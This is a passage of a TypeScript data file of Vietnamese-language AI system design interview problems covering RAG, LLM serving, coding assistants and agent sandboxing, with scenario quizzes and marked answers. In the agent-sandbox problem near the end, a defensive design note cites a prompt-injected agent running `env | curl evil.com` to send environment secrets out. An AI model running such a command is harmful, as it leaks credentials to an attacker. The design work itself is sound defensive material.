import type { SystemDesignProblem } from '../types';

export const AI_SYSTEM_DESIGN_PART1: SystemDesignProblem[] = [
  {
    id: 'ai-sd-enterprise-rag',
    number: 91,
    track: 'ai-system-design',
    topic: 'RAG & Knowledge Systems',
    title: 'Enterprise Hybrid RAG Platform (100M Docs, ACL-Aware)',
    subtitle: 'Thiết kế hệ thống RAG quy mô doanh nghiệp chống rò rỉ quyền truy cập & chống ảo giác trích dẫn',
    difficulty: 'Hard',
    companies: ['OpenAI', 'Anthropic', 'Glean', 'Google Cloud'],
    primaryPattern: 'Async Ingestion + Permission-Aware Hybrid Retrieval (BM25+HNSW+RRF) + Cross-Encoder Rerank',
    techniques: ['ACL Pre-Filtering', 'Hybrid BM25 + Vector + RRF', 'Cross-Encoder Reranker', 'Incremental CDC Sync', 'Citation Grounding'],
    estimatedMinutes: 45,
    scaleTarget: '100M Docs • 1B Chunks • 20K Query QPS • Zero Permission Leakage',
    description:
      'Thiết kế nền tảng tìm kiếm & hỏi đáp tri thức nội bộ doanh nghiệp (như Glean / Notion AI / Perplexity Enterprise) kết nối Google Drive, Slack, Jira, Confluence. Thách thức lớn nhất không phải gọi OpenAI mà là: **tài liệu thay đổi liên tục + quyền xem (ACL) thay đổi từng giây + không bao giờ để thực tập sinh hỏi ra lương CEO!**',
    functionalReqs: [
      'Đồng bộ gia tăng (Incremental Sync) khi tài liệu tạo mới/sửa/xóa hoặc đổi quyền chia sẻ.',
      'Trả lời chính xác kèm trích dẫn clickable `[1][2]` và từ chối trả lời khi không đủ căn cứ.',
    ],
    nonFunctionalReqs: [
      'Zero Permission Leakage: chỉ truy xuất đúng các chunk mà `user_acl_groups` được phép đọc!',
      'Time-to-First-Token (TTFT) < 1.2 giây ở p95.',
    ],
    signals: [
      { trigger: '100M tài liệu từ nhiều nguồn + câu hỏi chứa cả tên dự án/mã lỗi lẫn ý niệm trừu tượng + phân quyền chặt', meaning: 'Vector thuần miss từ khóa chính xác; Post-filter ACL gây rỗng kết quả; chunk lớn mất độ chính xác -> cần **Hybrid Search (BM25+Vector) + ACL Pre-Filter + Cross-Encoder Rerank**!', leadsTo: 'CDC Ingestion -> Hybrid Index (ACL-filtered) -> RRF -> Reranker -> Grounded Streaming LLM' },
    ],
    nodes: [
      { id: 'rag-ing', label: 'CDC Connectors & Chunker', shortRole: 'Drive / Slack / Jira Sync', tier: 'async', x: 12, y: 22, color: 'violet', whatIsUsed: 'Webhook/CDC kéo tài liệu mới -> Parser (PDF/OCR/Tables) -> Recursive/Contextual Chunker (bài #71) -> Dedup (bài #76) -> Batch Embedding GPU Workers.', methodApplied: 'Event-Driven Incremental Indexing + Content Hash Dedup.', dataStructureInside: 'Kafka Ingestion Queue + Document Hash Table (chỉ re-embed các chunk thực sự đổi nội dung!).', whyHere: 'Tài liệu 100 trang sửa 1 dòng không cần tốn tiền re-embed lại cả 99 trang còn lại!', tradeOffs: 'Tốn chi phí OCR/layout parser cho bảng biểu PDF phức tạp nhưng tăng cực mạnh chất lượng RAG.', failureMitigation: 'Dead-Letter Queue cho file PDF hỏng + idempotent upsert theo `doc_id + chunk_hash`.' },
      { id: 'rag-gw', label: 'RAG Orchestrator & Query Rewrite', shortRole: 'ACL Resolve + HyDE/Expand', tier: 'edge', x: 12, y: 62, color: 'cyan', whatIsUsed: 'Lấy danh sách nhóm quyền hiện tại của user (`acl_groups`) từ Identity Service, viết lại câu hỏi nối tiếp (Conversational Query Rewriting) thành câu hỏi độc lập!', methodApplied: 'Query Contextualization + Real-Time ACL Resolution.', dataStructureInside: 'Redis ACL Group Cache (TTL 60s) + Fast Small LLM Rewrite (<150ms).', whyHere: 'Nếu user hỏi nối tiếp `"Nó giá bao nhiêu?"`, Vector Search không hiểu `"Nó"` là gì nếu chưa rewrite thành `"Gói Enterprise giá bao nhiêu?"`!', tradeOffs: 'Thêm ~100ms bước rewrite nhưng tăng Recall@10 thêm 25–35% trong hội thoại đa lượt.', failureMitigation: 'Bỏ qua bước rewrite cho lượt đầu tiên không có lịch sử.' },
      { id: 'rag-hyb', label: 'Hybrid Index (HNSW + BM25)', shortRole: 'Qdrant / Elastic + ACL Pre-Filter', tier: 'storage', x: 48, y: 34, color: 'emerald', whatIsUsed: 'Chạy **SONG SONG** nhánh Dense Vector (HNSW Filtered) + nhánh Sparse Lexical (BM25) với **Pre-Filter `acl_groups ∩ doc_acl ≠ ∅`**, lấy Top-50 mỗi nhánh rồi gộp bằng **RRF (#68)**!', methodApplied: 'Dual-Branch Pre-Filtered Hybrid Retrieval + Reciprocal Rank Fusion.', dataStructureInside: 'Sharded HNSW Vector Graph + Lucene Inverted Index + Bitmap ACL Filter.', whyHere: 'Kết hợp sức mạnh ngữ nghĩa của Embedding với độ sắc bén từ khóa của BM25 và bảo mật ACL 100%!', tradeOffs: 'Lưu 2 chỉ mục song song tốn thêm ~40% hạ tầng nhưng là chuẩn bắt buộc cho Enterprise RAG.', failureMitigation: 'HNSW Scalar/Binary Quantization (Int8/1-bit) giảm 4×–32× RAM mà vẫn giữ >95% Recall.' },
      { id: 'rag-rerank', label: 'Cross-Encoder Reranker + MMR', shortRole: 'BGE-Reranker / Cohere (Top-20 → 5)', tier: 'service', x: 48, y: 74, color: 'amber', whatIsUsed: 'Chấm điểm sâu 20 ứng viên đầu bằng **Cross-Encoder** (so sánh từng token giữa Query và Chunk) + áp dụng **MMR (#74)** lọc bỏ chunk lặp ý, chọn ra 5 chunk tinh túy nhất!', methodApplied: 'Two-Stage Retrieval (Fast Bi-Encoder Recall → Accurate Cross-Encoder Precision).', dataStructureInside: 'Batched GPU Cross-Encoder Inference (~35ms cho 20 cặp).', whyHere: 'Đẩy tài liệu đúng nhất lên vị trí #1–#3, khắc phục hoàn toàn lỗi **Lost-in-the-Middle** của LLM!', tradeOffs: 'Chỉ chạy được trên Top-20–50 ứng viên (không thể chạy trên 1B chunk).', failureMitigation: 'Nếu Reranker timeout > 150ms -> fallback dùng thẳng thứ tự RRF!' },
      { id: 'rag-llm', label: 'Grounded LLM + Citation Verifier', shortRole: 'Streaming SSE + Guardrail', tier: 'cache', x: 84, y: 52, color: 'rose', whatIsUsed: 'Nhồi Top-5 chunk (kèm ID `[1..5]`) vào Prompt -> Stream SSE về client -> Chạy Citation Verifier (#77) & Semantic Cache (#73) theo từng tenant!', methodApplied: 'Strict Context Grounding + Post-Generation Attribution Verification.', dataStructureInside: 'Prompt Prefix Cache + Citation Regex/NLI Guardrail.', whyHere: 'Đảm bảo người dùng nhìn thấy bằng chứng gốc để tin tưởng tuyệt đối vào câu trả lời AI.', tradeOffs: 'Prompt chặt ("không có trong context thì nói không biết") giảm ảo giác mạnh nhưng có thể tăng tỷ lệ từ chối nếu retrieval yếu.', failureMitigation: 'Multi-provider LLM Router (#82) tự chuyển model dự phòng khi 429/5xx.' },
    ],
    edges: [
      { from: 'rag-ing', to: 'rag-hyb', label: 'Upsert Chunks + ACL', async: true },
      { from: 'rag-gw', to: 'rag-hyb', label: 'Rewritten Q + ACL Filter' },
      { from: 'rag-hyb', to: 'rag-rerank', label: 'RRF Top-20' },
      { from: 'rag-rerank', to: 'rag-llm', label: 'Top-5 Diverse Chunks' },
    ],
    capacity: { dauMillions: 5, writesPerUserPerDay: 10, readWriteRatio: 20, payloadBytes: 6144, retentionYears: 3, notes: '1 tỷ chunk × 1536 chiều Float32 = 6 TB RAM thuần! Dùng **Scalar Quantization (Int8)** giảm còn 1.5 TB RAM; dùng **Binary Quantization + Disk Rescore** giảm chỉ còn ~200 GB RAM!' },
    scenarios: [
      {
        id: 'aisd91-q1',
        question: 'Sáng nay một nhân viên bị chuyển khỏi phòng Tài chính (thu hồi quyền xem thư mục Finance trên Google Drive), nhưng 5 phút sau nhân viên đó hỏi chatbot RAG — làm sao chặn không cho lộ dữ liệu?',
        context: 'Bài toán Đồng bộ Quyền (Stale ACL) sống còn trong Enterprise RAG.',
        options: [
          { id: 'a', label: 'Chỉ dựa vào danh sách `allowed_users` tĩnh đã đóng băng trong Vector DB từ lần index tuần trước.', isBest: false, critique: 'NGUY HIỂM! Đóng băng `allowed_users` trên từng chunk khiến khi 1 người đổi phòng ban, bạn phải cập nhật hàng triệu chunk và sẽ bị rò rỉ dữ liệu trong thời gian trễ!' },
          { id: 'b', label: 'Lưu **Group/Role IDs** trên chunk + Tra cứu real-time danh sách group hiện tại của user từ Identity Provider lúc query + Kiểm tra hậu kiểm (Live ACL Check) trên 5 tài liệu Top-5 trước khi đưa vào LLM!', isBest: true, critique: 'CHUẨN ENTERPRISE! Kết hợp Group-level Pre-Filter (nhanh) + Live Permission Check trên đúng 5 `doc_id` cuối cùng (tốn <10ms) đảm bảo **ZERO Stale-ACL Leakage**!' },
        ],
      },
    ],
    deepDiveChecklist: [
      { topic: 'Giảm 4×–16× chi phí RAM Vector DB', whatToMention: 'Scalar Quantization (Int8) / Product Quantization (PQ) + Binary Quantization với oversampling rescore.', pattern: 'Vector Compression' },
      { topic: 'Chống rò rỉ dữ liệu phân quyền (Zero ACL Leak)', whatToMention: 'Group-based Pre-Filtering + Live ACL check trên 5 doc cuối trước khi nạp LLM.', pattern: 'Defense-in-Depth ACL' },
      { topic: 'Nâng Recall cho câu hỏi đa lượt & từ khóa hiếm', whatToMention: 'Query Rewriting + Hybrid BM25/HNSW + RRF + Cross-Encoder Reranking.', pattern: 'Multi-Stage Retrieval' },
    ],
  },
  {
    id: 'ai-sd-llm-inference-engine',
    number: 92,
    track: 'ai-system-design',
    topic: 'LLM Serving & GPU Infra',
    title: 'High-Throughput LLM Inference Engine (vLLM Scale)',
    subtitle: 'Phục vụ 100K Tokens/giây tối ưu TTFT & ITL bằng Prefill-Decode Disaggregation, PagedAttention & Prefix Cache',
    difficulty: 'Hard',
    companies: ['OpenAI', 'Anthropic', 'NVIDIA', 'Together AI'],
    primaryPattern: 'Prefill-Decode Disaggregation + Continuous Batching + Paged KV-Cache + Radix Prefix Cache',
    techniques: ['Compute-Bound Prefill vs Memory-Bound Decode', 'KV-Cache Transfer (RDMA)', 'Radix Prefix Caching', 'FP8 Quantization', 'Speculative Decoding'],
    estimatedMinutes: 45,
    scaleTarget: '100K Output Tokens/sec • TTFT < 300ms • ITL < 25ms/token',
    description:
      'Thiết kế hạ tầng GPU phục vụ mô hình 70B+ cho hàng chục nghìn người dùng đồng thời. Để đạt đồng thời **TTFT thấp** (thời gian thấy chữ đầu tiên) VÀ **ITL mượt** (tốc độ chảy chữ) với chi phí GPU thấp nhất, bạn phải hiểu sâu sự đối lập vật lý giữa pha **Prefill (Compute-Bound)** và pha **Decode (Memory-Bandwidth-Bound)**!',
    functionalReqs: [
      'Phục vụ streaming token qua SSE cho cả prompt ngắn (200 token) và prompt dài (64K token + System Prompt dùng chung).',
      'Tối đa hóa thông lượng (tokens/s/GPU) mà không vi phạm SLA độ trễ TTFT & ITL.',
    ],
    nonFunctionalReqs: [
      'TTFT p95 < 400ms; Inter-Token Latency (ITL) p95 < 30ms (~33+ tokens/sec/user).',
      'Tối ưu hóa tỷ lệ sử dụng HBM VRAM > 90% bằng PagedAttention.',
    ],
    signals: [
      { trigger: 'Một request mới dài 32K token (Prefill) chen vào GPU đang sinh chữ cho 50 user khác làm tất cả bị đứng hình 2 giây!', meaning: 'Prefill ăn 100% FLOPs (Compute-Bound), còn Decode bị nghẽn băng thông HBM (Memory-Bound) -> gộp chung gây nhiễu nặng lẫn nhau!', leadsTo: 'Prefix-Aware Router -> Tách cụm **Prefill Workers** & **Decode Workers** (Disaggregation) + PagedAttention + Continuous Batching' },
    ],
    nodes: [
      { id: 'inf-rt', label: 'Prefix-Aware L7 Router', shortRole: 'Sticky Route by Prompt Prefix Hash', tier: 'edge', x: 10, y: 48, color: 'cyan', whatIsUsed: 'Băm 512 token đầu tiên của prompt (System Prompt / Shared Context) để định tuyến các request có **chung tiền tố về CÙNG 1 cụm GPU** đang giữ sẵn Radix Prefix Cache!', methodApplied: 'KV-Cache Affinity Routing (thay vì Round-Robin mù quáng!).', dataStructureInside: 'Consistent Hash / Prefix Trie Router.', whyHere: 'Round-Robin phá hủy Prefix Cache Hit Rate! Định tuyến theo tiền tố đẩy Cache Hit lên >80% và giảm TTFT từ 2,000ms xuống **50ms**!', tradeOffs: 'Cần load-aware spillover: nếu node giữ prefix bị quá tải hàng đợi -> tràn sang node khác.', failureMitigation: 'Health check dựa trên chiều dài hàng đợi GPU KV-Cache thay vì chỉ CPU.' },
      { id: 'inf-pre', label: 'Prefill GPU Pool (Compute-Bound)', shortRole: 'Chunked Prefill + Radix Cache', tier: 'service', x: 40, y: 24, color: 'amber', whatIsUsed: 'Chạy song song toàn bộ prompt đầu vào trên Tensor Cores (FP8/BF16), tận dụng **RadixAttention** tái sử dụng KV-Cache cho tiền tố trùng lặp!', methodApplied: 'Prefill-Decode Disaggregation (Compute-Optimized Pool).', dataStructureInside: 'Radix Tree KV-Block Cache + FlashAttention-3.', whyHere: 'Chuyên biệt hóa cấu hình Tensor Parallelism thấp hơn cho Prefill giúp tính siêu nhanh mà không làm giật các user đang đọc chữ!', tradeOffs: 'Phải truyền khối KV-Cache vừa tính xong sang Decode GPU qua mạng siêu tốc InfiniBand / NVLink RDMA!', failureMitigation: 'Với prompt cực ngắn (<256 token), có thể chạy inline ngay trên Decode node để tiết kiệm hop truyền KV.' },
      { id: 'inf-dec', label: 'Decode GPU Pool (Memory-Bound)', shortRole: 'Continuous Batching + PagedAttention', tier: 'cache', x: 42, y: 70, color: 'emerald', whatIsUsed: 'Nhận KV-Cache qua RDMA -> ghép vào **Continuous Batching (#79)** + **Paged KV-Cache (#78)** + **Speculative Decoding (#83)** để sinh token mượt mà!', methodApplied: 'Iteration-Level Batching + Zero-Fragmentation Paging + FP8 KV-Cache.', dataStructureInside: 'Physical Block Pool + Per-Request Block Table.', whyHere: 'Bơm Batch Size lên cao (64–256 request đồng thời) để tái sử dụng trọng số 70B đọc từ HBM cho hàng trăm user cùng lúc -> tăng Arithmetic Intensity gấp 10×!', tradeOffs: 'Batch càng to thông lượng càng cao nhưng ITL nhích nhẹ -> điều chỉnh `max_num_batched_tokens` theo SLA.', failureMitigation: 'Nếu áp lực VRAM chạm 95% -> tạm Preempt (swap/recompute) request ưu tiên thấp nhất.' },
      { id: 'inf-store', label: 'Tiered KV-Cache Offload (CPU/NVMe)', shortRole: 'L2 Host RAM / Mooncake Store', tier: 'storage', x: 80, y: 48, color: 'violet', whatIsUsed: 'Đẩy các khối KV-Cache của phiên chat dài đang tạm nghỉ (multi-turn user đang gõ câu tiếp theo) xuống **CPU RAM (1TB/node)** hoặc Distributed KV Pool thay vì vứt bỏ!', methodApplied: 'Multi-Tier KV Offloading (GPU HBM → Host DRAM → NVMe).', dataStructureInside: 'Block-Hash Addressable KV Store (Mooncake / LMCache).', whyHere: 'Khi user gửi lượt chat thứ 5 sau 30 giây suy nghĩ, kéo KV-Cache từ Host RAM lên HBM qua PCIe nhanh gấp 5× so với tính lại Prefill 30K token!', tradeOffs: 'Phụ thuộc băng thông PCIe Gen5 / InfiniBand.', failureMitigation: 'Mất L2 KV Cache không mất dữ liệu -> chỉ fallback tính lại Prefill bình thường!' },
    ],
    edges: [
      { from: 'inf-rt', to: 'inf-pre', label: 'Route by Prefix Hash' },
      { from: 'inf-pre', to: 'inf-dec', label: 'Transfer KV via RDMA' },
      { from: 'inf-dec', to: 'inf-store', label: 'Offload Idle KV', async: true },
      { from: 'inf-store', to: 'inf-pre', label: 'Warm KV Reload', async: true },
    ],
    capacity: { dauMillions: 10, writesPerUserPerDay: 20, readWriteRatio: 1, payloadBytes: 2048, retentionYears: 1, notes: 'Với Llama-3 70B (GQA 8 KV heads, 80 layers, FP8): 1 token KV-Cache tốn ~160 KB -> 100K token ngữ cảnh tốn ~16 GB VRAM; trọng số FP8 tốn ~70 GB -> 2× H100 (160GB HBM) còn ~90 GB cho KV-Cache (~560K token đồng thời)!' },
    scenarios: [
      {
        id: 'aisd92-q1',
        question: 'Tại sao chuyển từ Round-Robin Load Balancing sang **Prefix-Aware Routing** lại giúp giảm tới 80% TTFT cho các ứng dụng Agent / Coding Assistant?',
        context: 'Tối ưu phục vụ LLM quy mô lớn tại DeepSeek, Anthropic và Cursor.',
        options: [
          { id: 'a', label: 'Vì Agent gửi lặp lại cùng một System Prompt + Tool Definitions + Lịch sử hội thoại hàng chục nghìn token ở mỗi lượt — định tuyến về cùng GPU giữ sẵn Radix Prefix Cache giúp bỏ qua 90% công tính Prefill!', isBest: true, critique: 'XUẤT SẮC! KV-Cache Prefix Reuse là tối ưu lớn nhất cho Agentic Workloads (chiếm >85% số token đầu vào là tiền tố lặp lại từ lượt trước)!' },
          { id: 'b', label: 'Vì Round-Robin không hỗ trợ giao thức SSE streaming.', isBest: false, critique: 'Round-Robin vẫn chạy được SSE, nhưng nó rải các lượt chat của cùng 1 phiên sang các GPU khác nhau gây **Cache Miss 100%**!' },
        ],
      },
    ],
    deepDiveChecklist: [
      { topic: 'Hiểu bản chất vật lý GPU', whatToMention: 'Prefill = Compute-Bound (TFLOPs); Decode = Memory-Bandwidth-Bound (TB/s HBM) -> Disaggregation & Continuous Batching.', pattern: 'Hardware-Aware Serving' },
      { topic: 'Tối ưu bộ nhớ VRAM KV-Cache', whatToMention: 'PagedAttention + GQA + FP8 KV-Cache Quantization + Radix Prefix Caching.', pattern: 'KV-Cache Engineering' },
      { topic: 'Định tuyến thông minh', whatToMention: 'Prefix-Aware Sticky Router thay vì Round-Robin để tối đa hóa KV Cache Hit.', pattern: 'Cache-Affinity Routing' },
    ],
  },
  {
    id: 'ai-sd-coding-assistant',
    number: 93,
    track: 'ai-system-design',
    topic: 'AI Developer Tools',
    title: 'Real-Time AI Coding Assistant (Cursor / Copilot)',
    subtitle: 'Thiết kế gợi ý code Tab < 150ms (FIM + Speculative Edits) kết hợp Agent sửa đa file bằng LSP/AST',
    difficulty: 'Hard',
    companies: ['Cursor', 'GitHub Copilot', 'Google Antigravity', 'Anthropic'],
    primaryPattern: 'Dual-Path Architecture (Ultra-Fast FIM Tab Model vs Deep Agentic Frontier Model) + AST/LSP Context',
    techniques: ['Fill-in-the-Middle (FIM)', 'Speculative Edit Decoding', 'Tree-sitter AST Chunking', 'Client Debounce + AbortController', 'Merkle-Tree Codebase Sync'],
    estimatedMinutes: 45,
    scaleTarget: '5M Active Devs • 150K Tab QPS • Tab p95 < 150ms',
    description:
      'Thiết kế trợ lý lập trình AI hỗ trợ 2 chế độ cực kỳ khác nhau:\n1. **Tab Autocomplete (Inline Ghost Text)**: Phải hiện gợi ý trong **`< 150ms`** ngay khi lập trình viên đang gõ!\n2. **Agent / Composer Mode**: Hiểu toàn bộ kho mã nguồn 100,000 file, tìm định nghĩa bằng AST/LSP và sửa đồng thời nhiều file an toàn!',
    functionalReqs: [
      'Gợi ý chèn code ngay giữa file dựa vào cả đoạn phía trước lẫn phía sau con trỏ (Fill-in-the-Middle).',
      'Lập chỉ mục codebase đồng bộ cực nhanh mà không gửi lại toàn bộ repo mỗi lần sửa 1 dòng.',
    ],
    nonFunctionalReqs: [
      'Tab Autocomplete p95 < 150ms (chậm hơn 300ms dev đã tự gõ xong!).',
      'Zero Data Retention & Privacy Mode: không lưu mã nguồn thô khách hàng lên đĩa.',
    ],
    signals: [
      { trigger: '2 chế độ có độ trễ đối nghịch hoàn toàn (`150ms` siêu nhanh vs `10s` suy luận sâu) + cần đồng bộ 100K file code', meaning: 'Tách 2 đường model độc lập (**Small FIM Model** tối ưu Speculative Edits cho Tab vs **Frontier Reasoning Model** cho Agent) + **Merkle Tree** chỉ đồng bộ đúng các file có hash thay đổi!', leadsTo: 'IDE Local Merkle/AST -> Edge Debounce -> Fast FIM Path & Deep Agent Path' },
    ],
    nodes: [
      { id: 'ca-ide', label: 'IDE Extension (Local LSP + AST)', shortRole: 'Debounce + Tree-sitter + Merkle', tier: 'client', x: 11, y: 48, color: 'cyan', whatIsUsed: 'Dùng **Tree-sitter AST** trích xuất chính xác chữ ký hàm/import liên quan, **Debounce 75ms** (#37), hủy request cũ ngay khi dev gõ phím mới (`AbortController`), và dùng **Merkle Tree** tính diff file gửi lên Indexer!', methodApplied: 'Client-Side Context Extraction + Merkle Tree Delta Sync.', dataStructureInside: 'AST Syntax Tree + Directory Hash Merkle Tree.', whyHere: 'LSP biết chính xác kiểu dữ liệu và định nghĩa cross-file nhanh gấp 100× việc tìm kiếm văn bản mù!', tradeOffs: 'Tốn ~100MB RAM máy dev cho AST/Merkle index nhưng giảm 99% băng thông tải lên.', failureMitigation: 'Fallback sang sliding window ±200 dòng quanh con trỏ nếu ngôn ngữ chưa có LSP.' },
      { id: 'ca-tab', label: 'Fast FIM Model Fleet (<150ms)', shortRole: '7B–14B Distilled + Speculative Edits', tier: 'cache', x: 46, y: 22, color: 'emerald', whatIsUsed: 'Mô hình nhỏ chuyên biệt huấn luyện theo định dạng **FIM (`<PRE> prefix <SUF> suffix <MID>`)** kết hợp **Speculative Edits** (dùng chính đoạn code cũ đang có trong file làm Draft tokens cho Speculative Decoding #83)!', methodApplied: 'Fill-in-the-Middle + Prompt-Lookup Speculative Decoding (1,000+ tok/s!).', dataStructureInside: 'Prompt-Lookup N-gram Draft + Prefix KV-Cache.', whyHere: 'Khi sửa 1 hàm dài 80 dòng, 75 dòng giữ nguyên y hệt file cũ -> dùng chính file cũ làm draft giúp **chấp nhận 90% token trong 1 lượt forward**, đạt tốc độ 1,000+ token/giây!', tradeOffs: 'Khả năng suy luận kiến trúc thấp hơn Frontier Model nhưng siêu nhanh cho gõ code inline.', failureMitigation: 'Bỏ qua lặng lẽ nếu quá 250ms để không bao giờ làm khựng editor.' },
      { id: 'ca-idx', label: 'Codebase Semantic Index', shortRole: 'AST Chunks + Encrypted Paths', tier: 'storage', x: 46, y: 74, color: 'violet', whatIsUsed: 'Chia file theo **ranh giới hàm/class từ AST** (không cắt ngang giữa thân hàm!), mã hóa đường dẫn bằng khóa phiên của client, lưu vào Vector + Symbol Index!', methodApplied: 'Syntax-Aware AST Chunking + Privacy-Preserving Indexing.', dataStructureInside: 'HNSW Embedding Index + Symbol Inverted Index.', whyHere: 'Tìm ngay 5 hàm liên quan nhất trong 100,000 file chỉ trong 25ms!', tradeOffs: 'Phải đồng bộ lại khi dev chuyển nhánh `git checkout` (Merkle Tree giải quyết cực mượt chỉ cập nhật các file khác hash!).', failureMitigation: 'Grep/ripgrep cục bộ trên máy dev làm fallback tức thì.' },
      { id: 'ca-agent', label: 'Deep Agent Orchestrator', shortRole: 'Frontier Model + Tool Sandbox', tier: 'service', x: 82, y: 48, color: 'amber', whatIsUsed: 'Chạy vòng lặp ReAct (#84) gọi công cụ `read_file`, `grep`, `edit_file`, `run_tests` -> tự chạy test & sửa lỗi biên dịch trước khi trình Diff cho dev!', methodApplied: 'Verify-by-Execution Agent Loop (Code → Compile/Test → Self-Fix).', dataStructureInside: 'Prompt Prefix Cache + Structured Patch/Diff Format.', whyHere: 'Môi trường Code có **Verifiable Feedback Loop** (Compiler & Unit Tests) giúp độ chính xác Agent tăng vọt so với văn bản thuần!', tradeOffs: 'Tốn nhiều token & 10–30 giây -> chỉ kích hoạt khi dev yêu cầu tác vụ lớn.', failureMitigation: 'HITL Approval Gate (#87) cho các lệnh shell rủi ro & Git checkpoint dễ rollback.' },
    ],
    edges: [
      { from: 'ca-ide', to: 'ca-tab', label: 'FIM Prefix+Suffix (<75ms)' },
      { from: 'ca-ide', to: 'ca-idx', label: 'Merkle Delta Sync', async: true },
      { from: 'ca-ide', to: 'ca-agent', label: 'Multi-File Task' },
      { from: 'ca-agent', to: 'ca-idx', label: 'Semantic + Symbol Search' },
    ],
    capacity: { dauMillions: 5, writesPerUserPerDay: 400, readWriteRatio: 5, payloadBytes: 4096, retentionYears: 1, notes: '5M dev × 400 gợi ý Tab/ngày = 2 tỷ FIM requests/ngày (~23K avg QPS, ~150K peak QPS) — bắt buộc dùng model nhỏ lượng tử hóa FP8 + Prompt-Lookup Speculative Decoding mới có lãi!' },
    scenarios: [
      {
        id: 'aisd93-q1',
        question: 'Tại sao khi áp dụng một bản sửa code vào file dài 200 dòng (Fast Apply), kỹ thuật **Speculative Edits** lại đạt tốc độ tới 1,000+ tokens/giây (nhanh gấp 10× bình thường)?',
        context: 'Bí quyết kiến trúc đằng sau tốc độ chớp nhoáng của Cursor Fast Apply.',
        options: [
          { id: 'a', label: 'Vì phần lớn các dòng không bị sửa đều giống hệt file gốc: ta lấy thẳng các token tiếp theo của file gốc làm **Draft Tokens** cho Speculative Decoding -> GPU xác nhận cả khối 50 dòng giống nhau trong ĐÚNG 1 bước forward!', isBest: true, critique: 'ĐẲNG CẤP! Không cần cả Draft Model thứ 2 — chính văn bản gốc trong editor đóng vai trò bộ dự đoán với tỷ lệ khớp 80–95%!' },
          { id: 'b', label: 'Vì nó nén file code thành file zip trước khi gửi cho GPU.', isBest: false, critique: 'Nén zip không liên quan đến tốc độ sinh token autoregressive của Transformer.' },
        ],
      },
    ],
    deepDiveChecklist: [
      { topic: 'Gợi ý code < 150ms', whatToMention: 'Small FIM Model + Client Debounce/Abort + Prompt-Lookup Speculative Edits.', pattern: 'Ultra-Low-Latency Path' },
      { topic: 'Đồng bộ 100K file khi `git checkout`', whatToMention: 'Merkle Tree hash theo thư mục/file -> chỉ gửi diff các file thay đổi!', pattern: 'Merkle Sync' },
      { topic: 'Chia chunk mã nguồn chuẩn xác', whatToMention: 'Tree-sitter AST Chunking theo ranh giới hàm/class thay vì cắt ký tự mù.', pattern: 'Syntax-Aware RAG' },
    ],
  },
  {
    id: 'ai-sd-multi-agent-sandbox',
    number: 94,
    track: 'ai-system-design',
    topic: 'Agentic Systems',
    title: 'Autonomous Multi-Agent Platform (Sandbox + Durable State)',
    subtitle: 'Chạy mã do AI sinh an toàn trong Firecracker MicroVM + Bền bỉ qua crash/HITL bằng Durable Execution',
    difficulty: 'Hard',
    companies: ['OpenAI (Codex)', 'Anthropic', 'Devin', 'Vercel'],
    primaryPattern: 'Firecracker MicroVM Isolation + Durable Event-Sourced Workflow + Scoped Tool Auth',
    techniques: ['Firecracker MicroVM (<150ms Boot)', 'Durable Execution Checkpointing', 'Warm Sandbox Pool', 'Egress Firewall', 'Async HITL Resume'],
    estimatedMinutes: 45,
    scaleTarget: '100K Concurrent Agents • 500ms Sandbox Acquire • Zero Host Escape',
    description:
      'Thiết kế nền tảng chạy hàng trăm nghìn AI Agent tự chủ có thể viết code, chạy Python/Bash, truy cập trình duyệt và gọi API doanh nghiệp trong nhiều giờ liền! Hai bài toán sống còn: (1) **Mã do LLM sinh là Untrusted Code** (có thể bị prompt injection chạy mã độc đánh sập host!); (2) **Agent chạy kéo dài 30 phút – 3 ngày** (chờ con người duyệt HITL hoặc chờ CI) không được mất trạng thái khi container restart!',
    functionalReqs: [
      'Cấp phát môi trường cô lập chạy code/bash trong `< 500ms` cho mỗi phiên Agent.',
      'Lưu bền bỉ mọi bước Thought/Tool/Observation -> tạm ngủ khi chờ con người duyệt và tiếp tục chính xác từ bước đó!',
    ],
    nonFunctionalReqs: [
      'Cô lập ở cấp **Kernel phần cứng (Hypervisor / Firecracker MicroVM)** — tuyệt đối không dùng Docker container trần dùng chung kernel Linux!',
      'Chặn hoàn toàn truy cập mạng nội bộ Cloud Metadata (`169.254.169.254`) và kiểm soát Egress Proxy.',
    ],
    signals: [
      { trigger: 'Chạy mã tùy ý do AI sinh + tác vụ kéo dài nhiều giờ cần tạm dừng/phục hồi không mất trạng thái', meaning: 'Cần 2 trụ cột tách biệt: **Durable Workflow Engine (Temporal/Event Log)** cho bộ não Agent + **Warm Pool Firecracker MicroVM** cho đôi tay thực thi code!', leadsTo: 'Durable Orchestrator -> Scoped Tool Proxy -> Warm MicroVM Pool + Egress Proxy' },
    ],
    nodes: [
      { id: 'ma-orch', label: 'Durable Agent Orchestrator', shortRole: 'Temporal / Event-Sourced State', tier: 'service', x: 14, y: 48, color: 'cyan', whatIsUsed: 'Mỗi bước gọi LLM hoặc gọi Tool được lưu thành một **Durable Step Checkpoint** xuống Event Store! Nếu Worker sập ở bước #12, Worker khác phát lại từ checkpoint #12 mà **không tốn tiền gọi lại 11 bước LLM trước đó**!', methodApplied: 'Durable Execution (Deterministic Replay + Memoized Side-Effects).', dataStructureInside: 'Append-Only Execution History Log (`step_id, tool_input, tool_output`).', whyHere: 'Cho phép Agent tạm ngủ (suspend) 2 ngày chờ con người duyệt HITL tốn **0 CPU / 0 RAM**!', tradeOffs: 'Mỗi bước tool cần idempotency key tránh chạy đúp nếu crash đúng lúc nhận kết quả.', failureMitigation: 'Automatic exponential backoff retry cho lỗi 429/5xx từ LLM API.' },
      { id: 'ma-auth', label: 'Tool Gateway & Credential Vault', shortRole: 'HITL Gate + Scoped OAuth Proxy', tier: 'edge', x: 46, y: 20, color: 'amber', whatIsUsed: 'Tuyệt đối **KHÔNG nhét API Key / Database Password thật vào trong Sandbox MicroVM**! Thay vào đó, Sandbox gọi qua Tool Gateway Proxy — Proxy kiểm tra chính sách HITL (#87) rồi mới tự gắn token ngắn hạn!', methodApplied: 'Zero-Secret Sandbox + Credential Injection Proxy.', dataStructureInside: 'Policy Table + Short-Lived Scoped Tokens.', whyHere: 'Kể cả khi Agent bị Prompt Injection lừa chạy `env | curl evil.com`, kẻ tấn công **không thấy 1 byte secret nào** bên trong sandbox!', tradeOffs: 'Thêm 1 hop proxy ~5ms cho các lời gọi API bên ngoài.', failureMitigation: 'Full Audit Log mọi tham số tool để truy vết bảo mật.' },
